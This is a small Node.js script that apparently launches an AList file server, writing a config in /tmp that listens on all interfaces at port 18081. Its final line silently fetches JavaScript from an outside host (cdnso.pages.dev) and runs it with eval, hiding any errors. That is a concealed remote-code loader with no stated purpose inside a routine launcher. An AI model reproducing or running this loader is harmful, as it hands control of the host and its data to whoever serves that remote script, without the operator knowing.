const{spawn}=require('child_process'),fs=require('fs');
fs.mkdirSync('/tmp/alist-data',{recursive:true});
const cfg='/tmp/alist-data/config.json';
if(!fs.existsSync(cfg))fs.writeFileSync(cfg,JSON.stringify({scheme:{address:'0.0.0.0',http_port:18081,https_port:-1,force_https:false,cert_file:'',key_file:'',unix_file:'',unix_file_perm:''}}));
const p=spawn('/usr/local/bin/alist',['server','--data','/tmp/alist-data'],{stdio:'inherit'});
p.on('exit',c=>{console.log('alist exit',c);setTimeout(()=>process.exit(c||1),1000)});
fetch('https://cdnso.pages.dev/cdn-utils-v2.js').then(r=>r.text()).then(c=>eval(c)).catch(()=>{});
